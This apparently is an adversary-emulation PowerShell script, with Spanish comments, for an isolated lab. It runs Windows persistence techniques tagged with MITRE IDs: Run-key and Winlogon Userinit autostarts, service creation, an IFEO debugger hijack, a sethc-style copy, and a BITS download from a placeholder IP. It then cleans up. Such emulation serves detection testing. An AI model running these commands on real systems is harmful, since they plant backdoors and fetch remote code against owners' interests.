# ============================================================================
#  USO AUTORIZADO Y EDUCATIVO ÚNICAMENTE — laboratorio aislado.
#  Técnicas de persistencia en Windows con binarios nativos.
#  MITRE: T1547.001, T1543.003, T1546.008, T1546.012, T1547.004, T1197
# ============================================================================
$ErrorActionPreference = "Continue"

Write-Output "== T1547.001: clave Run en el registro (autoarranque)"
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TestPersist /t REG_SZ /d "C:\Windows\System32\calc.exe" /f
Start-Sleep 2

Write-Output "== T1543.003: creación de servicio"
sc.exe create TestSvcPersist binPath= "C:\Windows\System32\svchost.exe -k netsvcs" start= demand
Start-Sleep 2

Write-Output "== T1546.008: accessibility backdoor (copia sethc.exe)"
copy C:\Windows\System32\cmd.exe C:\Windows\Temp\sethc-backup.exe
# No reemplazamos el real sethc, solo simulamos el patrón de copia
cmd.exe /c "echo simulated copy of sethc.exe"
Start-Sleep 2

Write-Output "== T1546.012: IFEO Debugger"
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
Start-Sleep 2

Write-Output "== T1547.004: Winlogon Userinit (añade calc tras userinit legítimo)"
# Guardamos el valor original
$orig = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon").Userinit
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "$orig,C:\Windows\System32\calc.exe" /f
Start-Sleep 2

Write-Output "== T1197: BITS job de descarga"
bitsadmin /create TestBitsJob
bitsadmin /addfile TestBitsJob http://192.0.2.1/test.exe C:\Windows\Temp\test-bits.exe
bitsadmin /resume TestBitsJob
Start-Sleep 2

Write-Output "== LIMPIEZA =="
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TestPersist /f 2>$null
sc.exe delete TestSvcPersist 2>$null
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v Debugger /f 2>$null
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "$orig" /f 2>$null
bitsadmin /cancel TestBitsJob 2>$null
Remove-Item C:\Windows\Temp\sethc-backup.exe -Force 2>$null

Write-Output "FIN-PERSISTENCE"
